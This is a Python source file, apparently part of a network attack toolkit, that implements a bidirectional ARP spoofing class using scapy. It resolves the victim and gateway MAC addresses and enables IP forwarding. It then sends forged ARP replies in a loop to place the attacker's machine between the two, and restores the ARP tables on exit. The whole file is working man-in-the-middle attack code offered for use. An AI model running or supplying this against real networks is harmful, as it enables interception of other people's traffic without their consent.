"""
ARP Spoofing attack implementation.

Performs bidirectional ARP spoofing to intercept traffic between
a target and the gateway.
"""

import time
from typing import Optional

from rich.console import Console
from scapy.all import send, Ether, ARP

from pypathfinder.attacks.base import BaseAttack
from pypathfinder.utils.network import (
    get_mac,
    get_interface_info,
    enable_ip_forwarding,
    disable_ip_forwarding
)
from pypathfinder.utils.packets import build_arp_response

console = Console()


class ARPSpoofer(BaseAttack):
    """
    ARP Spoofing attack.
    
    Sends forged ARP responses to position the attacker between
    the target and gateway, allowing traffic interception.
    """
    
    name = "ARP Spoofer"
    description = "Intercept traffic via ARP cache poisoning"
    
    def __init__(
        self,
        target_ip: str,
        gateway_ip: str,
        interface: str,
        interval: float = 1.0,
        enable_forwarding: bool = True,
        bidirectional: bool = True
    ):
        """
        Initialize ARP Spoofer.
        
        Args:
            target_ip: IP address of the target/victim
            gateway_ip: IP address of the gateway/router
            interface: Network interface to use
            interval: Seconds between ARP packets
            enable_forwarding: Enable IP forwarding to pass traffic through
            bidirectional: Spoof both target and gateway (full MITM)
        """
        super().__init__(interface)
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interval = interval
        self.enable_forwarding = enable_forwarding
        self.bidirectional = bidirectional
        
        # Will be resolved during setup
        self.target_mac: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.attacker_mac: Optional[str] = None
        self._forwarding_was_enabled = False
    
    def _setup(self):
        """Resolve MAC addresses and enable IP forwarding."""
        # Get our MAC address
        info = get_interface_info(self.interface)
        self.attacker_mac = info.get("mac")
        
        if not self.attacker_mac:
            raise RuntimeError(f"Could not get MAC for interface {self.interface}")
        
        console.print(f"[dim]Attacker MAC: {self.attacker_mac}[/dim]")
        
        # Resolve target MAC
        console.print(f"[dim]Resolving MAC for target {self.target_ip}...[/dim]")
        self.target_mac = get_mac(self.target_ip, self.interface)
        
        if not self.target_mac:
            raise RuntimeError(f"Could not resolve MAC for target {self.target_ip}")
        
        console.print(f"[dim]Target MAC: {self.target_mac}[/dim]")
        
        # Resolve gateway MAC
        console.print(f"[dim]Resolving MAC for gateway {self.gateway_ip}...[/dim]")
        self.gateway_mac = get_mac(self.gateway_ip, self.interface)
        
        if not self.gateway_mac:
            raise RuntimeError(f"Could not resolve MAC for gateway {self.gateway_ip}")
        
        console.print(f"[dim]Gateway MAC: {self.gateway_mac}[/dim]")
        
        # Enable IP forwarding
        if self.enable_forwarding:
            console.print("[dim]Enabling IP forwarding...[/dim]")
            if enable_ip_forwarding():
                self._forwarding_was_enabled = True
                console.print("[green]IP forwarding enabled[/green]")
            else:
                console.print("[yellow]Warning: Could not enable IP forwarding[/yellow]")
    
    def _run(self):
        """Send spoofed ARP responses continuously."""
        console.print("\n[bold cyan]ARP Spoofing active[/bold cyan]")
        console.print(f"  [dim]Target:[/dim] {self.target_ip} ({self.target_mac})")
        console.print(f"  [dim]Gateway:[/dim] {self.gateway_ip} ({self.gateway_mac})")
        console.print(f"  [dim]Interval:[/dim] {self.interval}s")
        console.print(f"  [dim]Bidirectional:[/dim] {self.bidirectional}\n")
        
        # Build ARP packets
        # Tell target: "I am the gateway"
        pkt_to_target = build_arp_response(
            src_mac=self.attacker_mac,
            src_ip=self.gateway_ip,  # Claim to be gateway
            dst_mac=self.target_mac,
            dst_ip=self.target_ip
        )
        
        # Tell gateway: "I am the target" (for bidirectional)
        pkt_to_gateway = build_arp_response(
            src_mac=self.attacker_mac,
            src_ip=self.target_ip,  # Claim to be target
            dst_mac=self.gateway_mac,
            dst_ip=self.gateway_ip
        ) if self.bidirectional else None
        
        while self.running and not self._stop_event.is_set():
            try:
                # Send to target
                send(pkt_to_target, iface=self.interface, verbose=False)
                self.stats.packets_sent += 1
                
                # Send to gateway (bidirectional)
                if pkt_to_gateway:
                    send(pkt_to_gateway, iface=self.interface, verbose=False)
                    self.stats.packets_sent += 1
                
                # Status update
                if self.stats.packets_sent % 10 == 0:
                    console.print(
                        f"\r[dim]Packets sent: {self.stats.packets_sent}[/dim]",
                        end=""
                    )
                
                self._notify("packet_sent", {"count": self.stats.packets_sent})
                
            except Exception as e:
                self.stats.errors.append(str(e))
                console.print(f"\n[red]Error sending packet: {e}[/red]")
            
            # Wait for next interval
            self._stop_event.wait(self.interval)
        
        console.print()  # New line after status updates
    
    def _cleanup(self):
        """Restore ARP tables and disable IP forwarding."""
        console.print("\n[yellow]Restoring ARP tables...[/yellow]")
        
        # Restore target's ARP table (tell it the real gateway MAC)
        if self.target_mac and self.gateway_mac:
            restore_target = build_arp_response(
                src_mac=self.gateway_mac,
                src_ip=self.gateway_ip,
                dst_mac=self.target_mac,
                dst_ip=self.target_ip
            )
            
            # Send multiple times to ensure restoration
            for _ in range(5):
                send(restore_target, iface=self.interface, verbose=False)
            
            console.print(f"[green]Restored target's ARP entry for gateway[/green]")
        
        # Restore gateway's ARP table (tell it the real target MAC)
        if self.bidirectional and self.target_mac and self.gateway_mac:
            restore_gateway = build_arp_response(
                src_mac=self.target_mac,
                src_ip=self.target_ip,
                dst_mac=self.gateway_mac,
                dst_ip=self.gateway_ip
            )
            
            for _ in range(5):
                send(restore_gateway, iface=self.interface, verbose=False)
            
            console.print(f"[green]Restored gateway's ARP entry for target[/green]")
        
        # Disable IP forwarding if we enabled it
        if self._forwarding_was_enabled:
            console.print("[dim]Disabling IP forwarding...[/dim]")
            disable_ip_forwarding()
